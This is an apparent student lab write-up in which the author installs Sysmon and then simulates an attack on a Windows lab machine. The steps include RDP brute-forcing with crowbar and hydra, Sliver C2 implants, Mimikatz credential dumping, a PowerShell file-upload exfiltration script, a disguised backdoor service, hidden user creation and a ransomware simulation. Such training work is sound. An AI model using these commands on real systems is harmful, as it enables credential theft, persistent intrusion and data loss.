# Installing and configuring Sysmon:

Using this website: https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon I downloaded sysmon onto the Windows machine (wks1) extracted the file and moved the contents to the `Tools` directory,

Before installing I downloaded the sysmon config from this github: https://github.com/SwiftOnSecurity/sysmon-config and added `sysmonconfig-export.xml` into the `Tools` directory

Now with the files in the `Tools` directory open CMD as administrator, cd into `C:\Tools`, and enter the following command:

![image](https://github.com/user-attachments/assets/41d489eb-3f8a-4357-97ea-89978729efd1)

Now if you take a look in Windows Event Viewer you will see Sysmon is operational.

Deliverable 1:

![image](https://github.com/user-attachments/assets/427227dd-7df1-4d66-aed5-58138a1dfa1c)

***
# Lateral Movement:

To start off this section we have to make two files `users.txt` and `passwords.txt` where we are saving the usernames and passwords for the users on the domain.

![image](https://github.com/user-attachments/assets/ffce854e-61cd-4519-b624-1983772c6c7d)

Now we will want to install crowbar. Just typing in `crowbar` to the terminal will install it if not already installed:

![image](https://github.com/user-attachments/assets/f6acad7a-5045-4ac2-8c40-5df64cd860de)

On the Windows machine, remote desktop must be enabled. This is simple to do just type "Remote desktop settings" into the search bar and you'll see a button to enable it.

Now on the Kali machine run the following command with the files that were made before

Deliverable 2:

![image](https://github.com/user-attachments/assets/193cdbe1-46c1-4905-9958-dabdc5a79a1c)


Using hydra you can achieve a similar result.

Deliverable 3:

![image](https://github.com/user-attachments/assets/125b7cfa-1bbe-464f-8420-c77af95fd4f3)

Using "xfreerdp" we can rdp into the Windows machine with the information (admin or not) 

Deliverable 4:

![image](https://github.com/user-attachments/assets/c9175581-fcfc-4ad5-865f-87bdafa278fa)

On the Kali machine start Sliver-server and Sliver-client and on the server start MTLS then back on the Windows machine run the implant from last time as administrator

![image](https://github.com/user-attachments/assets/5f24043f-2292-40fc-bfd7-b3b0c0ba742a)

Now that we're connected to the kali machine go back into sliver and run the commands `execute -o hostname` and `execute -o Net localgroup administrators`

![image](https://github.com/user-attachments/assets/c576e448-058c-4f2a-b4d7-08929e6b22bd)

Then we can run the command `execute -o powershell Get-MpComputerStatus`

Deliverable 5:

![image](https://github.com/user-attachments/assets/72c5de7c-43b2-48be-9470-1d719bdb3055)

Now we need to download the Sysinternals to the Kali box which we can download here: https://learn.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite 

Once they're downloaded we need to make sure they're copied into “/var/www/html/files/” Once they are we can upload this to the Windows machine with Sliver:

![image](https://github.com/user-attachments/assets/e86b1416-3d46-442c-ab8a-dad53be22122)

Deliverable 6:

![image](https://github.com/user-attachments/assets/69c7beec-ab96-471e-bca6-207468437c4d)

Now we will be simulating mimikatz.

We start this in the Kali box using the command `git clone https://github.com/g4uss47/Invoke-Mimikatz`

The output should look like this:

![image](https://github.com/user-attachments/assets/a25891aa-6fcb-4d2f-9f56-089c46881a31)

Back in the terminal running sliver-client use the `shell` command. The output should look like this:

![image](https://github.com/user-attachments/assets/cba4a20d-2eeb-4776-b1e5-f55c8fb103f5)

***
# Method 2:

If you don’t want Mimikatz to touch the disk of your target, you can use these commands:

```
Import-Module .\Invoke-Mimikatz.ps1
Invoke-Mimikatz -Command "sekurlsa::logonpasswords"
```
Note: In order to get this to work I first had to run ` Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope Process` It wouldn't work until I did this.

The output should look like this (Deliverable 7):

![image](https://github.com/user-attachments/assets/4203eb72-aa7d-428d-aee2-01ce898a8d72)

***
# Execution, Exfiltration, and Impact

Deliverable 8:

This screenshot shows that I ran the command `systeminfo | findstr /B /C:"OS Name" /C:"OS Version" >> C:\Users\Public\Documents\info2.txt` via rdp on my Kali terminal and a file was made showing the OS Version of windows that the victim box was running:

![image](https://github.com/user-attachments/assets/18733294-29dc-4d1e-ab6b-91c802d82c3d)

This screenshot shows the same idea but with ipconfig /all using the command `ipconfig /all >> C:\Users\Public\Documents\info.txt`

![image](https://github.com/user-attachments/assets/10ff205b-a62a-4109-a401-f0102af6af7b)

And this final screenshot show's a similar idea using the command wmic service get name,displayname,pathname,startmode |findstr /i "auto" |findstr /i /v "c:\windows" >> C:\Users\Public\Documents\info3.txt

![image](https://github.com/user-attachments/assets/88a530f6-60ac-41c4-b35d-bc2eb7dc84da)

***
# Exfiltration 

To start this section I made a file named upload.ps1 containing this content:

Credit goes to alexlehm on github: https://gist.githubusercontent.com/alexlehm/bae63d78bd59c46f4170d27766d2db85/raw/b729ec867d7977295dfd7f98369becd5ca3de9ed/deploy.ps1


```
# upload file with form-data to a URL using powershell
# this works with binary files, no conversion happens to the file
#
# this can be used to deploy files on Appveryor

$File='result.zip';
$FilePath = Get-Item -Path $File;
$URL = "192.168.1.10/upload.php";

$fileBytes = [System.IO.File]::ReadAllBytes($FilePath);
$fileEnc = [System.Text.Encoding]::GetEncoding('iso-8859-1').GetString($fileBytes);
$boundary = [System.Guid]::NewGuid().ToString(); 
$EOL = "`r`n";

$bodyLines = ( 
    "--$boundary",
    "Content-Disposition: form-data; name=`"file`"; filename=`"$File`"",
    "Content-Type: application/octet-stream",
    "",
    $fileEnc,
    "--$boundary",
    "Content-Disposition: form-data; name=`"filename`"",
    "",
    $File,
    "--$boundary",
    "Content-Disposition: form-data; name=`"apikey`"",
    "",
    "abcd",
    "--$boundary--",
    "" 
) -join $EOL

Invoke-RestMethod -Uri $URL -Method Post -ContentType "multipart/form-data; boundary=`"$boundary`"" -Body $bodyLines
```

I then started a PHP server with the command `php -S 0.0.0.0:80`

![image](https://github.com/user-attachments/assets/4b4b2921-759b-41e8-ad86-59440d899a85)

And on sliver-client I uploaded upload.ps1 to the Windows machine:

![image](https://github.com/user-attachments/assets/89f8618a-c5a9-4d1a-a98d-31808f51ec62)

Windows box with up.ps1:

![image](https://github.com/user-attachments/assets/0bcf4802-bf85-4e9b-88ae-0cb06b968369)

We can also check that this was successful by going into the shell on sliver again and navigating to `C:\Users\Public\Documents` and using the `dir` command to see that up.ps1 is present.

Deliverable 9:

![image](https://github.com/user-attachments/assets/1968e289-5577-4c2d-961c-1f8bd245fc1b)

***
# Impact

Now I will be deploying a Windows Service as a backdoor. This is done by first generating a Windows service as an implant and deploying it onto the victim’s system.

```
profiles new --format service --skip-symbols --mtls 192.168.1.13 win-service

psexec -b C:\\Windows\\System32 -d 'Disk Scheduling Service' -s DskSch.exe -p win-service 192.168.1.13
```

Deliverable 10:

![image](https://github.com/user-attachments/assets/64274940-162d-4ad1-b95f-f24b2f143fb5)

***
# Ransomware Simulation

To get started on this section I first need to download the following files:

LoadObfuscatedScript.ps1

RansomwareSim.ps1

create-vsc.ps1

Dowloaded from here:

https://github.com/ashemery/scripts

File Passwords:

LoadScripts File = WORKSHOP2024

Ransomware File = D0ntD0Th1s@Hom3

Before starting the simulation we will need to run the create-vsc.ps1 once or more to generate a Volume Shadow Copy on the C: volume. (This must be done in a Administrator Powershell Session)

` Powershell.exe -noexit -ExecutionPolicy Bypass -File .\LoadObfuscatedScript.ps1 .\create-vsc.ps1 WORKSHOP2024`

This is what it'll look like when run:

![image](https://github.com/user-attachments/assets/9da232fe-6f3a-4715-8462-f1682b6c9a01)

Deliverable 11:

![image](https://github.com/user-attachments/assets/883e5805-a540-4190-81b9-a74a007dc64e)

Now on sliver we want to run the command `.\LoadObfuscatedScript.ps1 RansomwareSim.ps1 WORKSHOP2024`

The output should look like this:

![image](https://github.com/user-attachments/assets/c2f94455-96ea-409e-a5d7-81d1c43a75ed)

Deliverable 12:

Encryption:

![image](https://github.com/user-attachments/assets/5b2f76cb-5b1f-4bc4-89aa-35ce84b54f55)

Decryption:

![image](https://github.com/user-attachments/assets/b25a10b5-be5f-40c0-ae62-1da82224a34c)

***
# Reflection

This lab was long and tough. While I was working on this lab there were never any big issues that occurred during the process but rather a lot of little issues that kept preventing progress. The thing that got me the most was the syntax. The software that was being used was *very* particular about how it wanted things to be inputted and on occasion, this brought me to a halt because there were times when something wouldn't work well while using Sliver but would work without an issue on the regular Powershell. 

On the part where we had to enter these commands:

```
execute -o Powershell.exe -nop -wind hidden -Exec Bypass "C:\Windows\SysWOW64\cmd.exe"

execute -o net user /add user2 'Passw0rd!'

execute -o net user /add user1 'Passw0rd!'
``` 

It just wouldn't work whether I used it in Sliver or Powershell and I ended up having to find a new way to use those same commands and ended up finding these:

```
Start-Process -WindowStyle Hidden -FilePath "powershell.exe" -ArgumentList "-NoProfile -ExecutionPolicy Bypass -Command C:\Windows\SysWOW64\cmd.exe"
Start-Process -FilePath "cmd.exe" -ArgumentList "/c net user user2 'Passw0rd!' /add"
Start-Process -FilePath "cmd.exe" -ArgumentList "/c net user user1 'Passw0rd!' /add"
```

These modified commands worked in the exact same way but it was actually able to play nice with the command lines but I am still unsure what was causing this issue to occur other than the fact that PowerShell doesn't recognize the term "execute".

Those were the only big issues I found myself dealing with during this lab and overall I am feeling a lot more confident with Sliver and Powershell.